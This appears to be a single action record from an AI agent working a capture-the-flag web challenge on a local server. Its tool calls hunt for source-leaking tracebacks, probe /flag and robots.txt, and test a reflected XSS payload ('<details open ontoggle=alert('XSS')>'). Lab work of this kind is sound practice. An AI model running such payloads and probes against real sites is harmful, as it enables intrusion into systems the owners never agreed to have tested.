# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"paren_500_details","params":{"max-body-size":4096,"query":{"name":"("},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32955/page"},"reason":"查看 name=( 的 500 响应是否带 traceback 泄露源码","tool_name":"do_http_request"},{"identifier":"flag_path","params":{"max-body-size":2048,"timeout":10,"url":"http://127.0.0.1:32955/flag"},"reason":"探测 /flag 路由","tool_name":"do_http_request"},{"identifier":"robots_path","params":{"max-body-size":2048,"timeout":10,"url":"http://127.0.0.1:32955/robots.txt"},"reason":"探测 robots.txt 是否有路径提示","tool_name":"do_http_request"},{"identifier":"details_payload_full","params":{"max-body-size":4096,"query":{"name":"\u003cdetails open ontoggle=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:32955/page"},"reason":"确认 details ontoggle payload 是否完整反射","tool_name":"do_http_request"}],"identifier":"probe_500_and_paths"}
```

